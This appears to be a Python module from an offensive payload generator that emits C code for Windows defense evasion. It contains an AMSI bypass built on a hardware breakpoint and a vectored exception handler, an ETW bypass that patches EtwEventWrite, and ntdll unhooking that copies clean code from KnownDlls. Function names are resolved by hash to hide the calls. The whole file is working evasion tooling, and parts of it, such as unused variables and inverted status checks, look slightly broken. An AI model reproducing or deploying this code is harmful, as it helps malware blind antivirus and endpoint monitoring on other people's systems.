class _amsi_bypass:
    def __init__(self):
        self.name = "amsi-bypass"
        self.desc = "AMSI Bypass via HWBP + VEH monitoring DR0"

    def gen_header(self):
        return "int _patch_amsi(void);\nvoid _cleanup_amsi(void);"

    def gen_helpers(self):
        return """
static void* _veh_handle = 0;
static void* _amsi_scan_addr = 0;

static long _veh_handler(struct _EXCEPTION_POINTERS* exc_info) {
    if (!exc_info) return EXCEPTION_CONTINUE_SEARCH;

    if (exc_info->ExceptionRecord->ExceptionCode != EXCEPTION_SINGLE_STEP)
        return EXCEPTION_CONTINUE_SEARCH;

    #if defined(_WIN64)
    if (exc_info->ContextRecord->Rip != (unsigned long long)_amsi_scan_addr)
        return EXCEPTION_CONTINUE_SEARCH;
    exc_info->ContextRecord->Rax = 0;
    #else
    if (exc_info->ContextRecord->Eip != (unsigned long)_amsi_scan_addr)
        return EXCEPTION_CONTINUE_SEARCH;
    exc_info->ContextRecord->Eax = 0;
    #endif

    return EXCEPTION_CONTINUE_EXECUTION;
}

typedef void* (__cdecl *fn_veh)(long, void*);

static int _set_dr0(void* addr) {
    CONTEXT ctx = {0};
    ctx.ContextFlags = CONTEXT_FULL | CONTEXT_DEBUG_REGISTERS;

    if (!GetThreadContext(GetCurrentThread(), &ctx))
        return 0;

    #if defined(_WIN64)
    ctx.Dr0 = (unsigned long long)addr;
    #else
    ctx.Dr0 = (unsigned long)addr;
    #endif

    ctx.Dr7 &= ~0xF0000;
    ctx.Dr7 |= 0x1;

    if (!SetThreadContext(GetCurrentThread(), &ctx))
        return 0;

    return 1;
}

static int _clear_dr0(void) {
    CONTEXT ctx = {0};
    ctx.ContextFlags = CONTEXT_FULL | CONTEXT_DEBUG_REGISTERS;

    if (!GetThreadContext(GetCurrentThread(), &ctx))
        return 0;

    ctx.Dr0 = 0;
    ctx.Dr7 &= ~0x1;

    if (!SetThreadContext(GetCurrentThread(), &ctx))
        return 0;

    return 1;
}

static void* _get_amsi_module(void) {
    void* h = GetModuleHandleA("amsi.dll");
    if (!h) {
        h = LoadLibraryA("amsi.dll");
        if (!h) return 0;
    }
    return h;
}
"""

    def gen_code(self, hash_target=None):
        return """
int _patch_amsi(void) {
    void* amsi_base = _get_amsi_module();
    if (!amsi_base) {
        printf("[DEBUG] _get_amsi_module failed\\n");
        return 0;
    }
    printf("[DEBUG] amsi_base: %p\\n", amsi_base);

    void* target = _resolve_export(amsi_base, 0x29FCD18EU);
    if (!target) {
        printf("[DEBUG] _resolve_export failed for AmsiScanBuffer\\n");
        return 0;
    }
    printf("[DEBUG] AmsiScanBuffer: %p\\n", target);

    _amsi_scan_addr = target;

    fn_veh add_veh = (fn_veh)GetProcAddress(GetModuleHandleA("kernel32.dll"), "AddVectoredExceptionHandler");
    if (!add_veh) {
        printf("[DEBUG] AddVectoredExceptionHandler not found\\n");
        return 0;
    }
    printf("[DEBUG] AddVectoredExceptionHandler: %p\\n", add_veh);

    _veh_handle = add_veh(1, (void*)_veh_handler);
    if (!_veh_handle) {
        printf("[DEBUG] AddVectoredExceptionHandler returned NULL\\n");
        return 0;
    }
    printf("[DEBUG] VEH handle: %p\\n", _veh_handle);

    if (!_set_dr0(target)) {
        printf("[DEBUG] _set_dr0 failed\\n");
        typedef long (__cdecl *fn_rem_veh)(void*);
        fn_rem_veh rem_veh = (fn_rem_veh)GetProcAddress(GetModuleHandleA("kernel32.dll"), "RemoveVectoredExceptionHandler");
        if (rem_veh) rem_veh(_veh_handle);
        return 0;
    }
    printf("[DEBUG] DR0 set successfully\\n");

    return 1;
}

void _cleanup_amsi(void) {
    if (_veh_handle) {
        typedef long (__cdecl *fn_rem_veh)(void*);
        fn_rem_veh rem_veh = (fn_rem_veh)GetProcAddress(GetModuleHandleA("kernel32.dll"), "RemoveVectoredExceptionHandler");
        if (rem_veh) rem_veh(_veh_handle);
        _veh_handle = 0;
    }
    _clear_dr0();
}
"""

    def _hash(self, name):
        h = 5381
        for c in name:
            h = ((h << 5) + h) + ord(c)
        return h & 0xFFFFFFFF


class _etw_bypass:
    def __init__(self):
        self.name = "etw-bypass"
        self.desc = "ETW Bypass patches EtwEventWrite to return STATUS_ACCESS_DENIED"

    def gen_header(self):
        return "int _patch_etw(void);"

    def gen_helpers(self):
        return """
static void* _get_ntdll_base(void) {
    #if defined(_WIN64)
    void* peb = (void*)__readgsqword(0x60);
    #else
    void* peb = (void*)__readfsdword(0x30);
    #endif

    if (!peb) return 0;

    void** ldr_ptr = (void**)((unsigned char*)peb + 0x18);
    void* ldr = *ldr_ptr;
    if (!ldr) return 0;

    void** list_ptr = (void**)((unsigned char*)ldr + 0x20);
    void* list_head = *list_ptr;
    void** entry = (void**)list_head;

    if (!entry || entry == (void**)list_head) return 0;
    entry = *(void***)entry;
    if (!entry || entry == (void**)list_head) return 0;

    return *(void**)((unsigned char*)entry + 0x20);
}
"""

    def gen_code(self, hash_target):
        return f"""
int _patch_etw(void) {{
    void* ntdll = _get_ntdll_base();
    if (!ntdll) return 0;

    void* target = _resolve_export(ntdll, 0x{hash_target:08X}U);
    if (!target) return 0;

    unsigned long old_protect = 0;
    if (!VirtualProtect(target, 16, PAGE_EXECUTE_READWRITE, &old_protect))
        return 0;

    unsigned char* patch_ptr = (unsigned char*)target;
    patch_ptr[0] = 0xB8u;
    *(unsigned int*)(patch_ptr + 1) = 0xC0000022u;
    patch_ptr[5] = 0xC3u;

    unsigned long tmp_protect = 0;
    VirtualProtect(target, 16, old_protect, &tmp_protect);

    typedef int (NTAPI *fn_flush)(void*, void*, unsigned long);
    fn_flush flush_fn = (fn_flush)_resolve_export(ntdll, 0x{self._hash('NtFlushInstructionCache'):08X}U);
    if (flush_fn) flush_fn((void*)-1, target, 16);

    return 1;
}}
"""

    def _hash(self, name):
        h = 5381
        for c in name:
            h = ((h << 5) + h) + ord(c)
        return h & 0xFFFFFFFF


class _unhook_ntdll:
    def __init__(self):
        self.name = "unhook-ntdll"
        self.desc = "ntdll Unhooking remaps clean .text from KnownDlls"

    def gen_header(self):
        return "int _unhook_ntdll(void);"

    def gen_helpers(self):
        return """
static void* _find_section(void* base, const char* name) {
    unsigned char* dos_hdr = (unsigned char*)base;
    unsigned int e_lfanew = *(unsigned int*)(dos_hdr + 0x3C);
    if (e_lfanew > 1024 || e_lfanew < 64) return 0;

    unsigned char* nt_hdr = dos_hdr + e_lfanew;
    unsigned short num_sections = *(unsigned short*)(nt_hdr + 6);

    unsigned char* sec_hdr = nt_hdr + 24 + 96;

    for (unsigned short i = 0; i < num_sections; i++) {
        int match = 1;
        for (int j = 0; j < 8; j++) {
            if (!name[j]) break;
            if (sec_hdr[i * 40 + j] != name[j]) {
                match = 0;
                break;
            }
        }
        if (match) return sec_hdr + (i * 40);
    }
    return 0;
}
"""

    def gen_code(self, hash_open, hash_map, hash_unmap, hash_close):
        return f"""
int _unhook_ntdll(void) {{
    void* ntdll = _get_ntdll_base();
    if (!ntdll) return 0;

    typedef int (NTAPI *fn_open)(void*, unsigned long, void*);
    typedef int (NTAPI *fn_map)(void*, void*, void**, unsigned long, unsigned long, void*, unsigned long, unsigned long, unsigned long, unsigned long);
    typedef int (NTAPI *fn_unmap)(void*, void*);
    typedef int (NTAPI *fn_close)(void*);

    fn_open open_fn = (fn_open)_resolve_export(ntdll, 0x{hash_open:08X}U);
    fn_map map_fn = (fn_map)_resolve_export(ntdll, 0x{hash_map:08X}U);
    fn_unmap unmap_fn = (fn_unmap)_resolve_export(ntdll, 0x{hash_unmap:08X}U);
    fn_close close_fn = (fn_close)_resolve_export(ntdll, 0x{hash_close:08X}U);

    if (!open_fn || !map_fn || !unmap_fn || !close_fn) return 0;

    wchar_t path[] = L"\\\\KnownDlls\\\\ntdll.dll";

    void* section = 0;
    if (!open_fn(&section, 0x00000020, 0)) return 0;

    void* clean_ntdll = 0;
    unsigned long view_size = 0;
    if (!map_fn(section, (void*)-1, &clean_ntdll, 0, 0, 0, &view_size, 0, 0, 0x02)) {{
        close_fn(section);
        return 0;
    }}

    void* text_sec = _find_section(ntdll, ".text");
    void* clean_sec = _find_section(clean_ntdll, ".text");

    if (!text_sec || !clean_sec) {{
        unmap_fn((void*)-1, clean_ntdll);
        close_fn(section);
        return 0;
    }}

    unsigned long text_size = *(unsigned int*)((unsigned char*)text_sec + 8);
    void* text_addr = (void*)((unsigned char*)ntdll + *(unsigned int*)((unsigned char*)text_sec + 12));
    void* clean_addr = (void*)((unsigned char*)clean_ntdll + *(unsigned int*)((unsigned char*)clean_sec + 12));

    unsigned long old_prot = 0;
    if (!VirtualProtect(text_addr, text_size, PAGE_EXECUTE_READWRITE, &old_prot)) {{
        unmap_fn((void*)-1, clean_ntdll);
        close_fn(section);
        return 0;
    }}

    CopyMemory(text_addr, clean_addr, text_size);

    unsigned long tmp_prot = 0;
    VirtualProtect(text_addr, text_size, old_prot, &tmp_prot);

    unmap_fn((void*)-1, clean_ntdll);
    close_fn(section);

    return 1;
}}
"""
